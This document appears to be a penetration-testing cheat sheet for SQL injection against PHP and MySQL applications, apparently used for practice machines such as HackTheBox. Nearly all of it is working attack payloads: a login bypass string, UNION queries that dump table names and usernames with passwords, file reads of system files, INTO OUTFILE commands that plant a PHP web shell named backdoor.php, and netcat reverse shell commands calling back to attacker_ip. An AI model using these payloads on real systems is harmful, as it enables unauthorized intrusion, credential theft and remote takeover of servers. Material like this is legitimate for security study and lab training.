## Goals
* Mainly for PHP and MySQL
* To attack on non-validated user inputs
* To know the database
* To execute remote code
* **SQL injection for PHP, can put in HTML textbox: `<?php echo system($_REQUEST["cmd"]); ?>`** . Then execute with custom cmd `http://nineveh.htb/department/manage.php?notes=/var/tmp/ninevehNotes.php&cmd=uname`

## 1. Authentication Bypass
Attack on non-validated username and password
* Key in username as `wronguser' or 1=1 LIMIT 1;#`
![image](https://user-images.githubusercontent.com/55306768/70786768-f2f01200-1dbf-11ea-989e-6c14c4de5e0b.png)

## 2. Enumerating the database
Basic check for SQL injection
* Key in ' or " in text input to see if any debug error.
* Key in ' or " in GET parameters to see if any debug error.
* Key in  **and 1 = 1** and **and 1 = 2** behind the suspected parameter to see the output difference.

## 3. Column Number Enumeration
Check if 7th column exists
* http://victim_ip/comment.php?id=738 **order by 7**

## 4. Understanding the layout of the output
If we have 6 columns, we can check which columns are display.
* http://victim_ip/comment.php?id=738 **union all select 1,2,3,4,5,6**

## 5. Extracting the data form the database
Assume 5th column can be shown.
* Get MySql version: http://victim-ip/comment.php?id=738 union all select 1,2,3,4,@@version,6
* Get Mysql user: http://victim-ip/comment.php?id=738 union all select 1,2,3,4,user(),6
* Get all table names: http://victim-ip/comment.php?id=738 union all select 1,2,3,4,table_name,6 FROM
information_schema.tables
* Get users: http://victim-ip/comment.php?id=738 union all select 1,2,3,4,column_name,6 FROM information_schema.columns where table_name='users'
* Get users and passwords: 0x3a is ":".
http://victim_ip/comment.php?id=738 union select 1,2,3,4,concat(name,0x3a,password),6 FROM users

## 6. Use SQL Injection for code execution
Notes:
* Linux may have user permission restriction.

**To load file**
* `http://victim_ip/comment.php?id=738 union select 1,2,3,4,load_file('c:/windows/system32/drivers/etc/hosts'),6 FROM users`

**To create file using outfile**
* `http://victim-ip/comment.php?id=738 union all select 1,2,3,4,"<?php echo shell_exec($_GET['cmd']);?>",6 into OUTFILE 'c:/xampp/htdocs/backdoor.php'`
* To put behind vulnerable param: `' union all select "<?php echo shell_exec($_GET['cmd']);?>" into OUTFILE '/var/www/backdoor.php' #`

Sample reverse shell payload for "cmd"
* Linux victim to execute reverse shell: `nc -nv attacker_ip 4444 -e /bin/bash`
* Windows victim to execute reverse shell: `nc.exe -nv attacker_ip 4444 -e cmd.exe`

